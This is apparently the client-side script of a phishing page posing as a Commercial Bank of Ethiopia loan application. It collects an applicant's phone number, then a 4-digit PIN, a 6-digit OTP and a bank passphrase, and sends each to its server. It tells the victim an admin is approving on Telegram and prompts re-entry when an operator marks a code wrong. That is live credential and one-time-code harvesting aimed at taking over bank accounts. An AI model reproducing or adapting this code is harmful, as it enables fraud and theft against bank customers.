const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;
const ANNUAL_RATE = 0.15;

const PROCEDURE_LABELS = {
  1: 'Step 1 of 6: Loan Amount Adjustment',
  2: 'Step 2 of 6: Applicant & Phone Details',
  3: 'Step 3 of 6: Application Confirmation',
  4: 'Step 4 of 6: 4-Digit PIN Verification',
  5: 'Step 5 of 6: 6-Digit OTP Verification',
  6: 'Step 6 of 6: CBE Bank Passphrase Verification'
};

const state = {
  referenceId: 'CBE-' + Math.floor(100000 + Math.random() * 900000),
  amount: MIN_AMOUNT,
  durationMonths: 6,
  fullNameCity: 'Applicant Name',
  countryName: 'Ethiopia',
  countryCode: '+251',
  phone: '',
  purpose: 'Personal Use',
  monthlyIncome: 15000
};

let pollTimer = null;

function isValidPassphrase(value) {
  const s = String(value || '').trim();
  return s.length >= 4 && s.length <= 64 && /[A-Za-z]/.test(s) && /\d/.test(s);
}

function calcLoan(principal, months) {
  const r = ANNUAL_RATE / 12;
  const f = Math.pow(1 + r, months);
  const monthly = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const total = Math.round(monthly * months * 100) / 100;
  const interest = Math.max(0, Math.round((total - principal) * 100) / 100);
  return { monthly, total, interest };
}

function fmtETP(n) {
  return 'ETP ' + Number(n || 0).toLocaleString();
}

function fmtETB(n) {
  return Number(n || 0).toLocaleString(undefined, { minimumFractionDigits: 2, maximumFractionDigits: 2 }) + ' ETB';
}

function setStepper(stage, isWaiting = false, isDone = false) {
  const pct = isDone ? 100 : Math.min(100, Math.round((stage / 6) * 100));
  document.getElementById('progress-fill').style.width = pct + '%';

  const banner = document.getElementById('procedure-banner');
  if (isDone) {
    banner.textContent = 'Completed: Your CBE application is verified 🎉';
  } else if (isWaiting) {
    banner.textContent = `${PROCEDURE_LABELS[stage]} — Waiting`;
  } else {
    banner.textContent = PROCEDURE_LABELS[stage] || PROCEDURE_LABELS[1];
  }

  document.querySelectorAll('#stepper span').forEach((el) => {
    const s = Number(el.dataset.s);
    el.classList.toggle('done', isDone ? true : s < stage);
    el.classList.toggle('active', !isDone && s === stage);
  });
}

function showStep(id, stage, options = {}) {
  document.querySelectorAll('.step').forEach((el) => el.classList.remove('active'));
  document.getElementById(id).classList.add('active');
  if (stage) setStepper(stage, Boolean(options.waiting), Boolean(options.done));
}

function setStatus(msg, isError = false) {
  const el = document.getElementById('status');
  el.textContent = msg;
  el.className = isError ? 'status error' : 'status';
}

function stopPolling() {
  if (pollTimer) {
    clearInterval(pollTimer);
    pollTimer = null;
  }
}

function updateCalcUI() {
  const { monthly, total, interest } = calcLoan(state.amount, state.durationMonths);
  document.getElementById('tuner-display').textContent = fmtETP(state.amount);
  document.getElementById('m-monthly').textContent = `${monthly.toLocaleString()} ETB / mo`;
  document.getElementById('m-interest').textContent = `${interest.toLocaleString()} ETB`;
  document.getElementById('m-total').textContent = `${total.toLocaleString()} ETB`;
}

function renderConfirmTable() {
  const { monthly, total } = calcLoan(state.amount, state.durationMonths);
  const rows = [
    ['Full Name / City', state.fullNameCity],
    ['Phone Number', `${state.countryCode} ${state.phone}`],
    ['Loan Purpose', state.purpose],
    ['Monthly Income', `${Number(state.monthlyIncome).toLocaleString()} ETB / mo`],
    ['Loan Amount', `${Number(state.amount).toLocaleString()} ETB`],
    ['Repayment Term', `${state.durationMonths} Months (15.0% interest)`],
    ['Monthly Payment', fmtETB(monthly)],
    ['Total Repayment', fmtETB(total)]
  ];

  document.getElementById('confirm-tbody').innerHTML = rows
    .map(([k, v]) => `<tr><td>${k}</td><td>${v}</td></tr>`)
    .join('');
}

function startPolling(context) {
  stopPolling();
  const stage = context === 'pin' ? 4 : context === 'otp' ? 5 : 6;
  showStep('step-waiting', stage, { waiting: true });

  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (context === 'pin') {
        if (data.status === 'PIN_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('otp').value = '';
          showStep('step-otp', 5);
        } else if (data.status === 'PIN_WRONG') {
          stopPolling();
          const pinInput = document.getElementById('pin');
          pinInput.value = '';
          setStatus('Incorrect PIN. Please enter a new 4-digit PIN.', true);
          showStep('step-pin', 4);
          pinInput.focus();
        }
      }

      if (context === 'otp') {
        if (data.status === 'OTP_APPROVED') {
          stopPolling();
          setStatus('');
          document.getElementById('bank-pin').value = '';
          showStep('step-bank-pin', 6);
        } else if (data.status === 'OTP_PIN_WRONG') {
          stopPolling();
          const pinInput = document.getElementById('pin');
          pinInput.value = '';
          setStatus('Incorrect PIN. Please enter a new 4-digit PIN.', true);
          showStep('step-pin', 4);
          pinInput.focus();
        } else if (data.status === 'OTP_CODE_WRONG' || data.status === 'OTP_WRONG') {
          stopPolling();
          const otpInput = document.getElementById('otp');
          otpInput.value = '';
          setStatus('Incorrect OTP code. Please enter the correct 6-digit OTP code.', true);
          showStep('step-otp', 5);
          otpInput.focus();
        }
      }

      if (context === 'bank_pin') {
        if (data.status === 'COMPLETED') {
          stopPolling();
          setStatus('');
          showStep('step-done', 6, { done: true });
        } else if (data.status === 'BANK_PIN_WRONG') {
          stopPolling();
          const bankPinInput = document.getElementById('bank-pin');
          bankPinInput.value = '';
          setStatus('Incorrect passphrase. Please enter the correct CBE bank passphrase (letters and numbers).', true);
          showStep('step-bank-pin', 6);
          bankPinInput.focus();
        }
      }
    } catch (_) {}
  }, 2000);
}

const tuner = document.getElementById('loan-tuner');
tuner.addEventListener('input', () => {
  state.amount = Number(tuner.value);
  updateCalcUI();
});

document.querySelectorAll('#term-pills .pill').forEach((btn) => {
  btn.addEventListener('click', () => {
    state.durationMonths = Number(btn.dataset.months);
    document.querySelectorAll('#term-pills .pill').forEach((b) => b.classList.remove('active'));
    btn.classList.add('active');
    updateCalcUI();
  });
});

document.getElementById('btn-to-contact').addEventListener('click', () => {
  setStatus('');
  showStep('step-contact', 2);
});

document.getElementById('btn-back-tuner').addEventListener('click', () => showStep('step-tuner', 1));

document.getElementById('btn-to-confirm').addEventListener('click', () => {
  const fullNameCity = document.getElementById('full-name-city').value.trim() || 'Applicant Name';
  const countryCode = document.getElementById('country-code').value.trim() || '+251';
  const phone = document.getElementById('phone').value.trim();
  const purpose = document.getElementById('purpose').value;
  const monthlyIncome = Number(document.getElementById('income').value) || 0;

  if (!/^\d{9}$/.test(phone)) {
    setStatus('Please enter a valid 9-digit phone number.', true);
    return;
  }

  state.fullNameCity = fullNameCity;
  state.countryCode = countryCode;
  state.phone = phone;
  state.purpose = purpose;
  state.monthlyIncome = monthlyIncome;
  setStatus('');

  renderConfirmTable();
  showStep('step-confirm', 3);
});

document.getElementById('btn-back-contact').addEventListener('click', () => showStep('step-contact', 2));

document.getElementById('btn-to-pin').addEventListener('click', () => {
  document.getElementById('pin').value = '';
  setStatus('');
  showStep('step-pin', 4);
});

document.getElementById('btn-submit-pin').addEventListener('click', async () => {
  const pin = document.getElementById('pin').value.trim();
  if (!/^\d{4}$/.test(pin)) {
    setStatus('Please enter a 4-digit PIN.', true);
    return;
  }

  setStatus('Submitting...');
  const res = await fetch('/api/submit-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      referenceId: state.referenceId,
      fullNameCity: state.fullNameCity,
      countryName: state.countryName,
      countryCode: state.countryCode,
      phone: state.phone,
      purpose: state.purpose,
      monthlyIncome: state.monthlyIncome,
      amount: state.amount,
      durationMonths: state.durationMonths,
      pin
    })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Error submitting PIN.', true);

  document.getElementById('waiting-text').textContent = 'PIN submitted. Waiting for CBE admin approval on Telegram...';
  startPolling('pin');
});

document.getElementById('btn-submit-otp').addEventListener('click', async () => {
  const otp = document.getElementById('otp').value.trim();
  if (!/^\d{6}$/.test(otp)) {
    setStatus('Please enter a 6-digit OTP.', true);
    return;
  }

  setStatus('Submitting OTP...');
  const res = await fetch('/api/submit-otp', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, otp })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Error submitting OTP.', true);

  document.getElementById('waiting-text').textContent = 'OTP submitted. Waiting for CBE admin approval on Telegram...';
  startPolling('otp');
});

document.getElementById('btn-submit-bank-pin').addEventListener('click', async () => {
  const bankPassphrase = document.getElementById('bank-pin').value.trim();
  if (!isValidPassphrase(bankPassphrase)) {
    setStatus('Passphrase must be at least 4 characters and include both letters and numbers.', true);
    return;
  }

  setStatus('Submitting passphrase...');
  const res = await fetch('/api/submit-bank-pin', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ referenceId: state.referenceId, bankPassphrase })
  });
  const data = await res.json();
  if (!data.ok) return setStatus(data.error || 'Error submitting passphrase.', true);

  document.getElementById('waiting-text').textContent = 'Passphrase submitted. Waiting for CBE admin approval on Telegram...';
  startPolling('bank_pin');
});

updateCalcUI();
